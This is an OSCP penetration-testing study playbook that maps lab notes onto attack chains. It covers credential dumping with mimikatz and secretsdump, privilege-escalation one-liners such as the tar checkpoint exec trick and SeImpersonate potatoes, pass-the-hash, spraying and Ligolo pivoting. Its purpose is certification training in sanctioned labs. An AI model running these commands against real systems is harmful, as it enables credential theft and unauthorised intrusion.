# OSCP Pattern Playbook (from your vault)

Goal: think in repeatable patterns, not isolated boxes. Updated against your AD lab notes (A/B/C), challenge labs, PG practice, HTB and privesc cheat sheets.

---

## 0) The One Mental Model

> Every machine gives you credentials. Every set of credentials opens the next machine. You are always one credential dump away from the next hop. If you're stuck, you haven't dumped hard enough — run lsassy, secretsdump, mimikatz, PSReadLine history, and config greps before assuming you need a new exploit.

`Enum fast → creds first → privesc checklist → dump/reuse → pivot → repeat`

---

## 1) Pattern Recognition (MOST IMPORTANT)

### Exploitation patterns repeated across your notes

- Recon → service-specific enum → creds → shell is your dominant chain.
- You win faster with credential paths than with custom exploit dev. Default to credentials.
- Web paths recur as: discovery (`ffuf`/`feroxbuster`/`gobuster`) → vuln (LFI/SQLi/upload/CVE) → reverse shell → local privesc.
- AD paths recur as: given creds → WinRM foothold → SeImpersonate → SYSTEM → dump → pivot → spray → lateral → PTH to DC.
- Standalone boxes recur as: niche service CVE (Aerospike, FreeSWITCH, Mobile Mouse, Unisql, Text4Shell, Usermin, VestaCP, JDWP) → low shell → cron/wildcard/PuTTY-registry/SeImpersonate → root.
- Pivoting appears as: foothold → `ligolo` → rescan internal → continue same enum/privesc loop.

### Most common privilege escalation paths you used

Linux (in vault frequency order):
1. `sudo -l` misconfig + GTFOBins (constant winner).
2. SUID abuse (`find`, `bash`, `vim`, `python`, `nmap`, `perl`).
3. Credential reuse from config/history (`/var/www`, `.env`, `config.php`, backup zips, `~/.bash_history`).
4. Cron/service writable scripts + PATH hijack.
5. Tar wildcard (`--checkpoint=1 --checkpoint-action=exec=sh shell.sh`) on cron'd backups.
6. Capabilities (`getcap -r /` → `cap_setuid` on python/perl).
7. NFS `no_root_squash`, Docker/LXD group, Kernel exploit (DirtyPipe/DirtyCow/OverlayFS/Baron Samedit) as fallback.

Windows (in vault frequency order):
1. `SeImpersonatePrivilege` → PrintSpoofer / SigmaPotato / JuicyPotato (this is the AD-MS01 default).
2. Service misconfiguration (unquoted path, weak service perms, writable binary — `accesschk.exe -uwcqv "Authenticated Users" *`).
3. Credential hunting + reuse (`unattend.xml`, `web.config`, registry password search, **PuTTY saved sessions**, `dir /s *pass*`).
4. AlwaysInstallElevated (`reg query` HKCU+HKLM both `0x1` → MSI payload via `msiexec /quiet /qn /i`).
5. Scheduled task abuse / Startup folder writable.
6. SAM/LSASS dump (`reg save` SAM+SYSTEM, `secretsdump LOCAL`, `mimikatz sekurlsa::logonpasswords`) → hash/credential reuse.
7. SeBackup/SeRestore token abuse → SAM dump.

### Recurring attack chains (clustered) — sharpened

Cluster A — **The OSCP AD spine** (A/B/C are the same skeleton, internalize it):
```
Given creds (Eric.Wallows-style) → evil-winrm to MS01
  → whoami /priv → SeImpersonatePrivilege → PrintSpoofer/SigmaPotato → SYSTEM
    → net localgroup Administrators <user> /add  (persistence)
      → Triad dump: nxc -M lsassy + impacket-secretsdump + mimikatz
        → ALSO check: PSReadLine history, windows.old SAM/SYSTEM, port 1433
          → Ligolo tunnel + route 10.10.x.0/24 (set up EARLY, before you need it)
            → nmap -sT -Pn internal range → spray (users.txt + hashes.txt) with --continue-on-success
              → MS02 win via ONE of three paths:
                  (a) windows.old SAM dump → local-admin hash (Lab A)
                  (b) MSSQL sql_svc (Kerberoasted) → xp_cmdshell → PrintSpoofer (Lab B)
                  (c) lsassy on MS02 with sprayed creds → domain hash directly (Lab C)
                → PTH to DC01 with evil-winrm -H → proof.txt
```

Cluster B — Linux web chain (very common standalone):
`HTTP enum → vhost/dir brute → web vuln (LFI/SQLi/upload/.git/CVE) → reverse shell → sudo/SUID/cred-reuse/cron → root`

Cluster C — Windows local privesc chain (very common standalone):
`foothold (CVE or stolen creds) → whoami /priv + service checks + WinPEAS → SeImpersonate / unquoted / weak-perm → SYSTEM → dump SAM/LSASS → reuse`

Cluster D — Niche service CVE → SYSTEM (your standalone Windows pattern):
`port-fingerprint odd port (1978, 8021, 9099) → searchsploit → run public PoC with msfvenom payload → low shell → SeImpersonate → SigmaPotato → SYSTEM`

Cluster E — Pivot continuation chain:
`own edge host → ligolo (tuntap + sysctl ip_forward=1) → autoroute or manual ip route add → nmap -sT -Pn → repeat AD chain internally`

Cluster F — Linux "cred from a file" chain (recurs in Crystal/Charlie/Frankfurt-style):
`anon FTP / .git / SNMP nsExtendObjects → leaked username or password → SSH or panel login → backup zip → zip2john → leaked secret in config → su → sudo -l → root`

---

## 2) OSCP-Style Attack Flow (Mental Playbook)

### Step-by-step exam methodology distilled from your notes

1. Fast map — full port scan in background (`nmap -sV -p- --min-rate 5000`), then `-sC` on hits.
2. Service-first branching — pick top exposed path: AD/SMB, web, WinRM (with given creds), SSH, MSSQL, niche-port CVE.
3. Initial access — prefer creds (provided, shares, roast, spray, leaks) before exploit rabbit holes.
4. Stabilize shell — `pty.spawn`, then `export TERM=xterm`, `stty raw -echo; fg` if needed.
5. Local privesc sprint — Linux 10-cmd routine; Windows "Privs → Services → Creds → Tasks → WinPEAS".
6. Credential expansion — harvest plaintext/hashes/tokens. **Always also check PSReadLine, windows.old, putty registry, .bash_history.**
7. Lateral movement — `evil-winrm`, `nxc winrm/smb` with `--continue-on-success`, `impacket-psexec/wmiexec`.
8. Pivot when blocked — start tunnel and repeat the same enum logic internally. Set up Ligolo BEFORE you need it.
9. Proof + notes hygiene — exact command, source of cred, path-to-root in 6 lines.

### Decision tree: Initial access → privesc → pivot

1) **Initial host found**
   - If you have given creds + WinRM (5985/5986): `evil-winrm` immediately.
   - If web exposed: vhost/dir brute first, then test LFI/SQLi/upload/.git/known-CVE.
   - If SMB/Kerberos exposed: SMB null/guest enum → `kerbrute userenum` → `GetNPUsers` (AS-REP) → spray.
   - If MSSQL exposed and creds exist: `mssqlclient.py -windows-auth` → `xp_cmdshell`.
   - If a weird port is open (1978/3003/8021/9099/8083/20000): fingerprint version → `searchsploit`.
   - If SNMP/UDP 161 open: `hydra` community strings → `snmpwalk -c public ... NET-SNMP-EXTEND-MIB::nsExtendObjects` (this leaks creds in your PG practice!).

2) **Low-priv shell gained**
   - Linux: `id` → `sudo -l` → `find -perm -4000` → `getcap -r /` → grep config creds → `crontab -l`+`/etc/cron*` → kernel.
   - Windows: `whoami` → `whoami /priv` → AlwaysInstallElevated reg check → `wmic service get` → `schtasks /query /fo LIST /v` → `dir /s *pass*` → WinPEAS.

3) **Admin/root gained**
   - Dump everything (SAM/LSASS, /etc/shadow, cred files, config files).
   - Test creds on every neighboring system with `nxc` spray.
   - If network is segmented: tunnel (Ligolo) → rescan → repeat.

### What to try first when you see X service

| Service | First-action playbook |
|---------|----------------------|
| 21 FTP | anonymous login → `ls -la`; if denied, `hydra ftp://` user-as-pass; download all files (especially PDFs → `exiftool` for usernames). |
| 22 SSH | credential reuse only — never brute first. After foothold, try with leaked id_rsa or web/app creds. |
| 80/443 HTTP | vhost + dir brute (`ffuf`/`feroxbuster -t 200 -s 200`) → check `/.git/`, `/robots.txt`, headers; LFI/SQLi/upload/known-CVE. |
| 88 Kerberos | `kerbrute userenum -d <DOMAIN> --dc <DC_IP> users.txt -t 100`; then `GetNPUsers` (AS-REP, no preauth). |
| 139/445 SMB | `enum4linux -a`, `smbclient -L //IP -N`, `smbmap -H IP`, `nxc smb IP -u '' -p ''`; check shares for creds. |
| 161/UDP SNMP | `hydra -P snmp-strings.txt snmp://IP`, then `snmpwalk -v2c -c public IP NET-SNMP-EXTEND-MIB::nsExtendObjects`. |
| 389 LDAP | `ldapsearch -x -H ldap://IP -b "DC=...,DC=..."`; with creds: `ldapdomaindump`. |
| 1433 MSSQL | `impacket-mssqlclient DOMAIN/USER:PASS@IP -windows-auth` → `xp_cmdshell` enable → RCE. |
| 3389 RDP | only after creds: `xfreerdp3 /u:USER /p:'PASS' /v:IP /dynamic-resolution +clipboard`. |
| 5985/5986 WinRM | with any cred or hash: `evil-winrm -i IP -u USER -p PASS` or `-H NTHASH`. |
| 8080+ web app | identify framework → version-specific CVE; read `/CHANGELOG`, `/admin`, JS bundles. |
| Odd port (1978/3003/8021/9099/20000) | `nc -nv IP PORT` to fingerprint banner → `searchsploit <product> <version>`. |

---

## 3) Weak Spots (Realistic — for tomorrow)

### Where coverage looks thin or inconsistent

1. NTLM relay, ticket abuse depth (silver/golden), and trust abuse appear rarely — **OK to skip on exam day; not in OSCP-A pattern.**
2. Linux exotic privesc (LD_PRELOAD/.so hijacking, logrotate, container escapes beyond docker/lxd group) — **rare in OSCP, do not chase.**
3. Manual exploit dev (BOF, ROP) is less represented — **also rare in current OSCP; not on critical path.**
4. Ligolo failure modes you haven't drilled enough: missing `ip_forward=1`, missing `tuntap` interface, autoroute adding wrong subnet, using `-sS` through tunnel (broken).
5. AD ACL abuse (GenericAll/WriteDACL → reset password / addmember) — show up in BloodHound but you have only one set of notes for them.

### Blind-spot patches you DO need to nail before tomorrow

These are not new techniques — they are the ones already in your notes that you must execute without hesitation:

- The 60-second AD opening: `evil-winrm` → `whoami /priv` → upload PrintSpoofer/nc64 → SYSTEM → add user to admins.
- The "triad dump" reflex on MS01: `nxc -M lsassy` + `impacket-secretsdump` + mimikatz, **all three, in parallel**.
- PSReadLine history check: `type C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` — Lab C's win.
- `windows.old` check on every Windows host: `dir C:\windows.old\Windows\System32\` — Lab A's win.
- Spray hashes AND passwords with `--continue-on-success` against MS02+DC at the same time.
- Three MS02 paths: windows.old SAM, MSSQL `xp_cmdshell`, lsassy with sprayed creds. Try all.
- Ligolo emergency fixes (memorize): `sudo sysctl -w net.ipv4.ip_forward=1` and `sudo ip route add 10.10.x.0/24 dev ligolo`.
- Always nmap through Ligolo with `-sT -Pn`. Never `-sS`, never masscan.

---

## 4) Time Strategy (UNDERRATED) — calibrated to your pattern

Your vault shows you win most often via service-led enum + credential chains + common-misconfig privesc. Best 24h strategy is speed and cutoffs, not depth-first rabbit holes.

### Optimal ~24-hour OSCP strategy

- **Phase 0 (first 20 min):** launch parallel `nmap -sV -p- --min-rate 5000` on every IP; build a service map board on paper.
- **Phase 1 (0:20–3:00):** AD set first. Use the given creds → take MS01 to SYSTEM. This is the most predictable points block in your notes.
- **Phase 2 (3:00–6:00):** Triad dump on MS01 + start Ligolo + spray internal hosts. Knock down MS02.
- **Phase 3 (6:00–10:00):** PTH to DC01, lock in AD points (40 pts). Then start standalone #1 (highest-probability foothold).
- **Phase 4 (10:00–16:00):** Standalone #2 + low-priv on remaining standalone.
- **Phase 5 (16:00–20:00):** Convert remaining standalone privescs; take one more break.
- **Phase 6 (20:00–22:00):** Buffer for screenshots, proof.txt + local.txt collection, retry sticky points.
- **Phase 7 (22:00–24:00):** Hard stop on new attacks. Verify proof.txt + local.txt for every flag, screenshot the `whoami` + `type proof.txt` for each.

### When to abandon a path (hard rules)

Abandon and rotate if any condition is met:
1. 45 minutes with no new artifact (cred, shell, hash, writable path, user list).
2. 30 minutes spent debugging one exploit without another independent path.
3. Repeated tool output but no new hypothesis after 2 iterations.
4. You are still in "generic enum" after focused service checks.

Before abandoning, log:
- what was tested,
- why it failed,
- one precise "resume trigger" (e.g., "resume if domain creds found").

### How to prioritize machines

Start order (your data supports this strongly):
1. **AD set first** — given creds + identical pattern across A/B/C = best points-per-hour. Don't deviate.
2. Standalone with credential-friendly surface (visible auth panel, FTP, SMB shares).
3. Standalone showing your fast-win privesc surface (`SeImpersonate`/PuTTY registry/SUID/sudo -l).
4. Hardest-looking custom-exploit standalone last unless it unlocks something.

Quick priority formula:
`Priority = (Foothold speed + Privesc speed + Credential spillover value) − rabbit-hole risk`

---

## 5) Exam-Day Script (strict execution)

### First 60 minutes (non-negotiable)

0–10 min:
- Start `nmap -sV -p- --min-rate 5000` on every target in parallel.
- Create per-machine note template (Ports, Creds, Access, PrivEsc, Proof, Screenshot timestamps).

10–25 min:
- AD set: `evil-winrm` with given creds → `whoami /priv` → confirm `SeImpersonatePrivilege` and `ps | findstr spoolsv`.
- Standalones: triage scan results; pick top exposed service.

25–45 min:
- AD: PrintSpoofer → SYSTEM → `net localgroup Administrators <user> /add` → triad dump → set up Ligolo proxy.
- Standalones: commit to one chain on the highest-probability box.

45–60 min:
- AD: spray dumped hashes against internal range; if MS02 hits, jump on it.
- Standalone: decision checkpoint at minute 60 — continue, rotate, or pivot.

### Calm structured execution loop (every 90 min)

1. **Plan (5 min):** choose highest-value next chain.
2. **Execute (65 min):** one focused chain only.
3. **Review (10 min):** artifact check (gained access/cred/path?).
4. **Record (10 min):** proof, commands, fallback note.

Stability rules:
- Never run blind commands without recording output source.
- After every shell, run your privesc checklist.
- After every privesc, test credential reuse on all known hosts.
- If stuck, switch machine before switching to exotic techniques.
- Take a 10-min break every 3 hours. Eat. Drink water. Stand up. Restart timer.

### Emergency anti-tilt protocol (2 minutes)

- Stop typing for 30 seconds.
- Re-read last successful artifact.
- Ask: "What changed since last progress?"
- Choose ONE of three actions only: rotate machine, pivot tunnel, or credential replay.
- Restart timer with a fresh 45-minute cutoff.

---

## 6) "If common path fails" fallback sheet

| Stuck on | First fallback | Second fallback |
|----------|---------------|-----------------|
| Web — no creds, no obvious vuln | `ffuf` with bigger wordlist (raft-medium-words.txt), check `/.git/`, vhost brute (`-H "Host: FUZZ.target"`) | source view JS for endpoints; check default creds for the framework |
| AD — given creds don't WinRM | try `nxc smb -u … -p …` to confirm; try `nxc winrm` with same; check `--local-auth` flag | password may be for the local user not domain; flip with/without DOMAIN\\ |
| MS01 — no SeImpersonate | check AlwaysInstallElevated registry; PowerUp; check writable services (`accesschk`); check `windows.old` | run WinPEAS; check user's own home dir for tools (admintool.exe-style) |
| Triad dump empty | run `nxc -M lsassy --local-auth`; pull SAM via reg save; check `C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` | check `windows.old`; check PuTTY saved sessions in registry |
| Ligolo no traffic | `sudo sysctl -w net.ipv4.ip_forward=1` then `sudo ip route add 10.10.x.0/24 dev ligolo` | restart agent on victim with `-ignore-cert`; recreate ligolo tuntap interface |
| Linux — sudo -l empty, no SUID | `getcap -r / 2>/dev/null`; `groups` for docker/lxd; cron jobs; check writable scripts in `/opt`; `ps aux | grep root` | check NFS exports, `/etc/exports`; kernel exploit last resort |
| MSSQL connect fails | check `--windows-auth` flag, try with hash `-hashes :NTHASH`, try Kerberos `-k -no-pass` after `export KRB5CCNAME=…` | check port 1433 actually open via tunnel with `-sT -Pn`; impersonation via `EXECUTE AS LOGIN` |
| Hash spray no hits internal | rebuild users.txt from secretsdump output (don't forget service accounts); spray with `--continue-on-success`; try `--local-auth` for local accounts | check if smb signing requires kerberos auth; try wmiexec / psexec instead of winrm |

---

## 7) Proof / Reporting hygiene

For every flag, immediately capture:
1. `ipconfig /all` (Win) or `ip a` (Linux) — your current host context.
2. `whoami` (Win) or `id` (Linux).
3. `type proof.txt` / `cat proof.txt` (or `local.txt`) in the SAME shell.

Take a single screenshot showing all three lines visible. Save with naming `host_proofUser.png`.

For the AD set, capture proof on all three hosts (MS01 local.txt, MS02 local.txt, DC01 proof.txt).

Final check before report: re-derive every command path so you can write the report from screenshots alone.
